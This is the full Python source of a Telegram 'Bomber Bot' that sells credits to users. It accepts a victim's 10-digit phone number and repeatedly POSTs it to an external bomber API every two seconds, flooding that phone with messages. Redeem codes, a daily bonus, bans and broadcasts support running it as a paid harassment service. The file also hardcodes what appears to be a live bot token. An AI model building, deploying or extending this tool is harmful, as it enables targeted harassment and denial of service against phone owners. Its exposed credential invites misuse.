import os
import json
import asyncio
import requests
import pytz
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, CallbackQueryHandler

# --- CONFIGURATION ---
BOT_TOKEN = "8522339331:AAFiiB6eBpfeoSp33xm1O5BtzQgPhgAnMl0"
ADMIN_ID = 7526655951
CHANNEL_LINK = "https://t.me/+5gvXCn0-7AoxYjA1"
BUY_CREDIT_USER = "@VORTEX8052"
DB_FILE = "users_db.json"
API_URL = "https://bomber-api-b65587ad9efc.herokuapp.com/start"

# --- DATABASE LOGIC ---
def load_db():
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, 'r') as f:
                data = json.load(f)
                if "banned" not in data: data["banned"] = []
                return data
        except: return {"users": {}, "codes": {}, "banned": []}
    return {"users": {}, "codes": {}, "banned": []}

def save_db(data):
    with open(DB_FILE, 'w') as f: json.dump(data, f, indent=4)

db = load_db()
active_attacks = {}

# --- COMMANDS ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    uid = str(user_id)
    
    if user_id in db["banned"]:
        await update.message.reply_text("❌ You are banned from using this bot.")
        return

    if uid not in db["users"]:
        db["users"][uid] = {"credits": 3, "last_bonus": "2000-01-01"}
        save_db(db)

    # Join Channel Suggestion
    join_kb = InlineKeyboardMarkup([[InlineKeyboardButton("📢 JOIN THE CHANNEL FOR FREE COINS AND UPDATES", url=CHANNEL_LINK)]])

    # Main Menu Buttons
    menu = [
        ["🚀 Start Bombing", "💰 My Wallet"],
        ["🎁 Redeem Code", "📅 Daily Bonus"],
        ["💳 Buy Credits", "ℹ️ Support"]
    ]
    if user_id == ADMIN_ID:
        menu.append(["🛠 Admin Panel", "📢 Broadcast"])

    await update.message.reply_text("👋 Welcome to Bomber Bot!", reply_markup=join_kb)
    await update.message.reply_text(
        "Admin Access Granted" if user_id == ADMIN_ID else "Select an option:",
        reply_markup=ReplyKeyboardMarkup(menu, resize_keyboard=True)
    )

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    user_id = update.effective_user.id
    uid = str(user_id)

    if user_id in db["banned"]: return

    user_data = db["users"].get(uid)
    state = context.user_data.get('state')

    # --- BUTTON REDIRECTS & ACTIONS ---
    if text == "ℹ️ Support":
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("💬 Join Support Channel", url=CHANNEL_LINK)]])
        await update.message.reply_text("Need help? Click below:", reply_markup=kb)
        return

    elif text == "💳 Buy Credits":
        admin_url = f"https://t.me/{BUY_CREDIT_USER.replace('@', '')}"
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("👤 Contact Admin", url=admin_url)]])
        await update.message.reply_text("Contact admin to purchase credits:", reply_markup=kb)
        return

    elif text == "🚀 Start Bombing":
        if user_id != ADMIN_ID and user_data['credits'] < 1:
            await update.message.reply_text("❌ Low Balance!")
            return
        await update.message.reply_text("📲 Enter 10-digit number to bomb:")
        context.user_data['state'] = 'AWAITING_PHONE'
        return

    elif text == "🎁 Redeem Code":
        await update.message.reply_text("🔑 Enter your Redeem Code:")
        context.user_data['state'] = 'AWAITING_CODE'
        return

    elif text == "💰 My Wallet":
        bal = "Unlimited" if user_id == ADMIN_ID else user_data['credits']
        await update.message.reply_text(f"💳 Wallet Status:\n💰 Balance: {bal}")
        return

    elif text == "📅 Daily Bonus":
        ist = datetime.now(pytz.timezone('Asia/Kolkata'))
        if ist.hour < 4:
            await update.message.reply_text("⏳ Bonus available after 4:00 AM IST.")
            return
        today = ist.strftime("%Y-%m-%d")
        if user_data.get("last_bonus") == today:
            await update.message.reply_text("❌ Already claimed today.")
        else:
            db["users"][uid]["credits"] += 2
            db["users"][uid]["last_bonus"] = today
            save_db(db)
            await update.message.reply_text("✅ 2 coins added!")
        return

    elif text == "🛠 Admin Panel" and user_id == ADMIN_ID:
        await update.message.reply_text(
            "🛠 **Admin Panel**\n\n"
            "• `/gen [name] [amt] [limit]`\n"
            "• `/ban [user_id]`\n"
            "• `/unban [user_id]`\n"
            "• `/broadcast [message]`"
        )
        return

    # --- INPUT STATE HANDLERS ---
    if state == 'AWAITING_CODE':
        context.user_data['state'] = None
        code = text.strip()
        if code in db["codes"]:
            c = db["codes"][code]
            if c['limit'] > 0:
                db["users"][uid]['credits'] += c['amt']
                db["codes"][code]['limit'] -= 1
                if db["codes"][code]['limit'] <= 0: del db["codes"][code]
                save_db(db)
                await update.message.reply_text(f"✅ Success! {c['amt']} coins added.")
            else: await update.message.reply_text("❌ Code limit reached.")
        else: await update.message.reply_text("❌ Invalid code.")

    elif state == 'AWAITING_PHONE':
        phone = text.strip()
        if len(phone) == 10 and phone.isdigit():
            context.user_data['state'] = None
            if user_id != ADMIN_ID:
                db["users"][uid]['credits'] -= 1
                save_db(db)
            await start_attack(update, context, phone)
        else:
            await update.message.reply_text("❌ Send a valid 10-digit number.")

# --- SHARED LOGIC ---
async def start_attack(update: Update, context: ContextTypes.DEFAULT_TYPE, phone):
    chat_id = update.effective_chat.id
    active_attacks[chat_id] = True
    stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton("🛑 Stop Attack", callback_data=f"stop_{chat_id}")]])
    await update.message.reply_text(f"🚀 Bombing {phone}...", reply_markup=stop_kb)
    
    async def loop():
        while chat_id in active_attacks:
            try: requests.post(API_URL, json={"phone": phone}, timeout=5)
            except: pass
            await asyncio.sleep(2)
        await context.bot.send_message(chat_id, "🛑 Attack Stopped.")
    asyncio.create_task(loop())

async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    cid = int(query.data.split("_")[1])
    if cid in active_attacks:
        del active_attacks[cid]
        await query.answer("Stopping...")

# --- ADMIN COMMANDS ---
async def gen_code(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    try:
        name, amt, lim = context.args[0], int(context.args[1]), int(context.args[2])
        db["codes"][name] = {"amt": amt, "limit": lim}
        save_db(db)
        await update.message.reply_text(f"🎫 Code `{name}` created ({amt} coins, {lim} uses).")
    except: await update.message.reply_text("Use: /gen name coins limit")

async def ban_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    try:
        target = int(context.args[0])
        if target not in db["banned"]:
            db["banned"].append(target)
            save_db(db)
            await update.message.reply_text(f"🚫 User {target} banned.")
    except: await update.message.reply_text("Use: /ban [id]")

async def unban_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    try:
        target = int(context.args[0])
        if target in db["banned"]:
            db["banned"].remove(target)
            save_db(db)
            await update.message.reply_text(f"✅ User {target} unbanned.")
    except: await update.message.reply_text("Use: /unban [id]")

async def broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    msg = " ".join(context.args)
    if not msg: return
    for uid in db["users"]:
        try: await context.bot.send_message(chat_id=int(uid), text=f"📢 **BROADCAST**\n\n{msg}")
        except: pass
    await update.message.reply_text("✅ Done.")

def main():
    # FIX: Higher timeouts to prevent ReadError and ConnectError
    app = Application.builder().token(BOT_TOKEN).connect_timeout(60).read_timeout(60).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("gen", gen_code))
    app.add_handler(CommandHandler("ban", ban_user))
    app.add_handler(CommandHandler("unban", unban_user))
    app.add_handler(CommandHandler("broadcast", broadcast))
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    app.run_polling()

if __name__ == "__main__":
    main()
